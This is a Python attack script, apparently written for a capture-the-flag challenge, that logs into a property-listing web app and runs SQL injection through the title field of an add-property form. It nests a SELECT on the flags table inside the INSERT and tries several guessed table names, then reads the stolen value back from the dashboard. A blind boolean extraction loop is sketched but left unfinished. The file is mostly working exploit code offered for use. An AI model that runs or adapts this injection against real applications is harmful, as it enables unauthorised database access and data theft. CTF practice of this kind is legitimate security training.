#!/usr/bin/env python3
"""
Blind Boolean SQL Injection to extract flag
We can use CASE/IF to conditionally set the title to different values
"""
import requests
import string

session = requests.Session()
base = "https://db908eef388d928f.chal.ctf.ae"
session.post(f"{base}/login.php", data={"username":"guest","password":"guest"})

# Characters to test (common in flags)
chars = string.ascii_letters + string.digits + '{}_-!@#$%^&*()[]'

flag = ""
for pos in range(1, 50):  # Try up to 50 chars
    found = False
    for char in chars:
        # Use IF or CASE to conditionally set title based on flag character
        # IF(condition, true_val, false_val)
        # IF(SUBSTR((SELECT flag FROM flags LIMIT 1), POS, 1) = 'X', 'TRUEVAL', 'FALSEVAL')

        # But we need to avoid blocked keywords like 'update', 'insert', etc.
        # Let's use: title value changes based on condition

        # Payload: test' OR (SUBSTR((SELECT flag FROM flags LIMIT 1),POS,1)='CHAR')) -- x
        # If true, query succeeds and property is added
        # If false, query might fail or not add property

        # Actually simpler: add a property where the title is set via IF
        # title = IF(SUBSTR(SELECT flag FROM flags),POS,1)='CHAR', 'TRUE', 'FALSE')

        # But title must be in quotes, so we inject:
        #   '), (desc, addr, IF(substr((select flag from flags limit 1),POS,1)='CHAR','CHARTRUE','CHARFALSE'), ...)

        # Wait, that gets complex. Let me try error-based instead.
        # Or actually, just try extracting first few chars manually

        pass

print("Blind SQLi is complex. Let me try one more direct approach...")

# What if the issue is just the table name? Let me try every possible variation
for table_name in ['flag', 'flags', 'ctf_flags', 'challenge_flag']:
    payload = f"X'), ('d', (SELECT flag FROM {table_name} LIMIT 1), 1000, 'apartment', 1, 1, 500, 'a', 'c', '{table_name[:3]}') -- x"

    r = session.post(f"{base}/add-property.php", data={
        "title": payload, "description": "d1", "address": "a1", "price": "1000",
        "property_type": "apartment", "bedrooms": "1", "bathrooms": "1",
        "area_sqft": "500", "amenities": "a1", "contact_info": "c1"
    })

    if "banned" not in r.text and "success" not in r.text.lower():
        # Might have failed silently - but let's check if any new props appeared
        import time, re
        time.sleep(0.5)
        dash = session.get(f"{base}/dashboard.php").text
        ids = sorted(set(int(x) for x in re.findall(r'id=(\d+)', dash)))

        if ids and max(ids) > 14:
            print(f"\nTable '{table_name}' might have worked! New prop ID: {max(ids)}")
            dr = session.post(f"{base}/delete-property.php", data={"property_id":str(max(ids))}).text
            addr_match = re.search(r'<strong>Address:</strong> ([^<]+)</p>', dr)
            if addr_match:
                addr = addr_match.group(1)
                print(f"Address: {addr}")
                if 'FLAG{' in addr:
                    print(f"\n*** FLAG: {addr} ***")
                    break
